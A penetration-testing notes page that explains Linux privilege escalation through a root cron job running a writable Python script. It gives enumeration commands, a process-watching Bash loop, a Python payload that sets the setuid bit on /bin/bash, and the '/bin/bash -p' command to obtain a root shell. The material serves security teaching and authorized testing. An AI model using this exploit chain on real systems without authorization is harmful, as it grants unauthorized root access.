---
title: "Writable Python Cron Scripts | Linux Privilege Escalation"
description: >-
  Cron Jobs - Modified Script (Python) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: clock
layout:
  title:
    visible: true
---

# Python Cron Script

## What It Is

Cron jobs create privilege escalation paths when recurring root tasks execute writable scripts, unsafe relative paths, or vulnerable processors. The key is to prove that a low-privileged user controls something that a privileged scheduled task will run. This specific page focuses on **Cron Jobs - Modified Script (Python)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
cat /etc/crontab
ls -la /etc/cron.*
systemctl list-timers --all
```

## Examples

We create a Bash script to analyze current processes and detect cron jobs running on the target machine:

```bash
#!/bin/bash

old_process=$(ps -eo user,command)

while true; do
	new_process=$(ps -eo user,command)
	diff <(echo "$old_process") <(echo "$new_process") | grep "[/>/<]" | grep -vE "script|command|kworker"
	old_process=$new_process
done
```

When running this script, we notice that the **root** user is running a Python script located in the `/opt/tmp.py` directory.

<figure><img src="../../.gitbook/assets/image (914).png" alt=""><figcaption></figcaption></figure>

We have the possibility to modify this Python script.

<figure><img src="../../.gitbook/assets/image (915).png" alt=""><figcaption></figcaption></figure>

We modify it to add the command to set a **setuid** on the binary `/bin/bash`, which will allow us to run a Bash shell with **root** privileges:

```python
#!/usr/bin/env python
import os
import sys
try:
     os.system('chmod u+s /bin/bash')
except:
     sys.exit()
```

After editing the script, we wait about a minute for the cron job to run.

Once the cron job is executed, we can get a Bash shell with **root** privileges by running the following command:

```bash
/bin/bash -p
```

<figure><img src="../../.gitbook/assets/image (916).png" alt=""><figcaption></figcaption></figure>
